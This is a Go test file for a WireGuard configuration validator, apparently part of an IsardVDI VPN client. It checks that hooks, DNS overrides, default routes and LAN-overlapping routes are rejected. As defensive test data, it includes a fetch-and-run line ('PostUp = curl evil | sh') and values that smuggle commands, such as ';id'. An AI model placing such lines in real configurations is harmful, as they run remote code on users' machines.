package wgconf

import (
	"fmt"
	"strings"
	"testing"
)

const good = "[Interface]\nAddress = 10.2.0.5/32\nPrivateKey = abc=\nMTU = 1420\n\n[Peer]\nPublicKey = def=\nEndpoint = h:443\nAllowedIPs = 10.2.0.0/16\nPersistentKeepalive = 25"

var lan = []string{"192.168.99.0/24"}

// tests/test_security.sh "VPN config allow-list".
func TestCheckAllowList(t *testing.T) {
	cases := []struct {
		name, conf string
		ok         bool
	}{
		{"IsardVDI's config", good, true},
		{"PostUp hook", good + "\nPostUp = curl evil | sh", false},
		{"PreUp hook", strings.Replace(good, "MTU = 1420", "PreUp=id", 1), false},
		{"PreDown/PostDown", good + "\nPreDown = x\nPostDown = y", false},
		{"DNS hijack", good + "\nDNS = 1.1.1.1", false},
		{"default route", strings.Replace(good, "10.2.0.0/16", "0.0.0.0/0", 1), false},
		{"IPv6 default route", strings.Replace(good, "10.2.0.0/16", "10.2.0.0/16, ::/0", 1), false},
		{"Table", good + "\nTable = off", false},
		{"SaveConfig", good + "\nSaveConfig = true", false},
		{"FwMark", good + "\nFwMark = 1", false},
		{"ListenPort", good + "\nListenPort = 1", false},
		{"lower-case key", good + "\npostup = id", false},
		{"garbage line", good + "\ngarbage line", false},
		{"another section", good + "\n[Evil]", false},
		{"two private /16+", strings.Replace(good, "10.2.0.0/16", "10.2.0.0/16, 10.3.0.0/20", 1), true},
		{"the LAN", strings.Replace(good, "10.2.0.0/16", "192.168.99.0/24", 1), false},
		{"comments and CRLF", strings.ReplaceAll(good, "\n", " # note\r\n"), true},
		{"hook behind a comment only", good + "\n# PostUp = id", true},
		{"ubuntu-22.04.sh: PostUp alone", "[Interface]\nPostUp = x", false},
	}
	for _, c := range cases {
		err := Check(c.conf, lan)
		if (err == nil) != c.ok {
			t.Errorf("%s: Check = %v, want ok=%v", c.name, err, c.ok)
		}
	}
}

func vpn(addr, allowed string) string {
	return fmt.Sprintf("[Interface]\nAddress = %s\nPrivateKey = k=\n[Peer]\nPublicKey = p=\nAllowedIPs = %s\n", addr, allowed)
}

// tests/test_audit.sh "2 VPN routes".
func TestCheckRoutesAudit(t *testing.T) {
	for _, r := range []string{"0.0.0.0/1, 128.0.0.0/1", "::/1, 8000::/1", "0.0.0.0/0", "10.0.0.0/8",
		"8.8.8.0/24", "10.2.0.0/16, 1.1.1.1/32", "", "10.2.0.0/16;id", ",", " ", ",10.2.0.0/16",
		"::ffff:10.2.0.0/112", "10.2.0.0/16/16", "10.2.0.0 /16x"} {
		if Check(vpn("10.2.0.5/32", r), lan) == nil {
			t.Errorf("AllowedIPs %q accepted", r)
		}
	}
	for _, r := range []string{"10.2.0.0/16", "10.2.0.0/16, 192.168.5.0/24", "172.31.0.0/16", "10.2.0.0/16,"} {
		if err := Check(vpn("10.2.0.5/32", r), lan); err != nil {
			t.Errorf("AllowedIPs %q refused: %v", r, err)
		}
	}
}

// tests/test_reaudit.sh "1 VPN networks (the LAN is faked as 192.168.1.0/24 and 10.50.0.0/16)".
func TestCheckRoutesReaudit(t *testing.T) {
	lan := []string{"192.168.1.0/24", "10.50.0.0/16"}
	for _, r := range []string{"192.168.1.1/32", "10.50.0.53/32", "10.50.0.0/16", "10.0.0.0/8",
		"010.2.0.0/16", "10.2.0.0/16, 0.0.0.0/1", "10.2.0.256/16", "10.2.0.0/05", "10.2.0.0/33"} {
		if Check(vpn("10.2.0.5", r), lan) == nil {
			t.Errorf("AllowedIPs %q accepted", r)
		}
	}
	for _, a := range []string{"10.0.0.2/1", "192.168.1.7", "8.8.8.8", "10.50.1.1", ""} {
		if Check(vpn(a, "10.2.0.0/16"), lan) == nil {
			t.Errorf("Address %q accepted", a)
		}
	}
	if err := Check(vpn("10.2.0.5", "10.2.0.0/16"), lan); err != nil {
		t.Errorf("IsardVDI-style config refused: %v", err)
	}
	if err := Check(vpn("10.2.0.5/32", "10.2.0.0/16"), lan); err != nil {
		t.Errorf("Address with /32 refused: %v", err)
	}
	// A route covering the DNS server (a single address among the local networks).
	if Check(vpn("10.2.0.5", "10.2.0.0/16, 10.1.1.0/24"), []string{"192.168.1.0/24", "10.1.1.1"}) == nil {
		t.Error("route covering the DNS server accepted")
	}
	// Local entries that aren't IPv4 (an IPv6 DNS server) are ignored, not fatal.
	if err := Check(vpn("10.2.0.5", "10.2.0.0/16"), []string{"fe80::1", "garbage"}); err != nil {
		t.Errorf("non-IPv4 local entries: %v", err)
	}
}

func TestCheckMessage(t *testing.T) {
	err := Check(good+"\nPostUp = x\nDNS = 1.1.1.1\nAllowedIPs = 0.0.0.0/0", lan)
	if err == nil || !strings.Contains(err.Error(), "unexpected setting(s): PostUp DNS AllowedIPs(see-below)\n") ||
		!strings.Contains(err.Error(), "Nothing was written.") {
		t.Fatalf("message: %v", err)
	}
}

func TestParseNet(t *testing.T) {
	n, ok := ParseNet("10.2.0.0/16", 32)
	if !ok || n.IP != 10<<24|2<<16 || n.Prefix != 16 {
		t.Fatalf("10.2.0.0/16: %+v %v", n, ok)
	}
	if n, ok := ParseNet("10.1.1.1", 32); !ok || n.Prefix != 32 {
		t.Fatalf("default prefix: %+v", n)
	}
	for _, s := range []string{"256.0.0.0", "1.2.3", "01.2.3.4", "1.2.3.4/", "1.2.3.4/033", "a.b.c.d", " 1.2.3.4"} {
		if _, ok := ParseNet(s, 32); ok {
			t.Errorf("%q parsed", s)
		}
	}
	if !Overlap(Net{10 << 24, 8}, Net{10<<24 | 2<<16, 16}) || Overlap(Net{10<<24 | 2<<16, 16}, Net{10<<24 | 3<<16, 16}) {
		t.Error("Overlap")
	}
	if !Overlap(Net{0, 0}, Net{8 << 24, 32}) {
		t.Error("/0 overlaps everything")
	}
}

func TestRoutes(t *testing.T) {
	two := "[Interface]\nAddress = 10.2.0.5\n[Peer]\nAllowedIPs = 10.2.0.0/16\nAllowedIPs = 192.168.2.0/24"
	peers := "[Peer]\nAllowedIPs = 10.3.0.0/16\n[Peer]\nAllowedIPs = 10.2.0.0/16, 10.3.0.0/16"
	cases := []struct {
		conf, want string
		usual      bool
	}{
		{vpn("10.2.0.5", "10.2.0.0/16"), "10.2.0.0/16", true},
		{vpn("10.2.0.5", "10.2.0.0/16 # note"), "10.2.0.0/16", true},
		{vpn("10.2.0.5", "10.2.0.0/16\r"), "10.2.0.0/16", true},
		{two, "10.2.0.0/16,192.168.2.0/24", false},
		{peers, "10.2.0.0/16,10.3.0.0/16", false},
		{vpn("10.2.0.5", "10.2.0.0/16, 10.1.1.1/32"), "10.1.1.1/32,10.2.0.0/16", false},
		{vpn("10.2.0.5", "192.168.50.0/24"), "192.168.50.0/24", false},
		{vpn("10.2.0.5", "10.2.0.0/20"), "10.2.0.0/20", false},
	}
	for _, c := range cases {
		r := Routes(c.conf)
		if strings.Join(r, ",") != c.want || UsualIsard(r) != c.usual {
			t.Errorf("Routes(%q) = %v (usual %v), want %s (usual %v)", c.conf, r, UsualIsard(r), c.want, c.usual)
		}
	}
}

func TestAddress(t *testing.T) {
	if a := Address(vpn("10.0.52.97/32", "10.2.0.0/16")); a != "10.0.52.97" {
		t.Errorf("Address = %q", a)
	}
	if a := Address("[Peer]\nAllowedIPs = 10.2.0.0/16"); a != "" {
		t.Errorf("no Address: %q", a)
	}
}

// bash's set_vpn_mtu (awk): replace in [Interface], add before the next section, or at the end.
func TestSetMTU(t *testing.T) {
	cases := []struct{ in, want string }{
		{"[Interface]\nMTU = 1420\nPrivateKey = k\n[Peer]\nMTU = 9\n", "[Interface]\nMTU = 1280\nPrivateKey = k\n[Peer]\nMTU = 9\n"},
		{"[Interface]\nPrivateKey = k\n\n[Peer]\nPublicKey = p", "[Interface]\nPrivateKey = k\n\nMTU = 1280\n[Peer]\nPublicKey = p\n"},
		{"[Peer]\nPublicKey = p\n[Interface]\nPrivateKey = k", "[Peer]\nPublicKey = p\n[Interface]\nPrivateKey = k\nMTU = 1280\n"},
		{"[Interface]\n  MTU=1420\nMTU = 1300\n", "[Interface]\nMTU = 1280\n"},
	}
	for _, c := range cases {
		if got := SetMTU(c.in, 1280); got != c.want {
			t.Errorf("SetMTU(%q) = %q, want %q", c.in, got, c.want)
		}
	}
}

func TestParseMTU(t *testing.T) {
	for s, want := range map[string]int{"": 0, "0": 0, "1280": 1280, "1500": 1500, "1420": 1420} {
		if n, err := ParseMTU(s); err != nil || n != want {
			t.Errorf("ParseMTU(%q) = %d, %v", s, n, err)
		}
	}
	for _, s := range []string{"1279", "1501", "0000", "abc", "12800", "1280 ", "-1280", "9000"} {
		if _, err := ParseMTU(s); err == nil {
			t.Errorf("ParseMTU(%q) accepted", s)
		}
	}
}
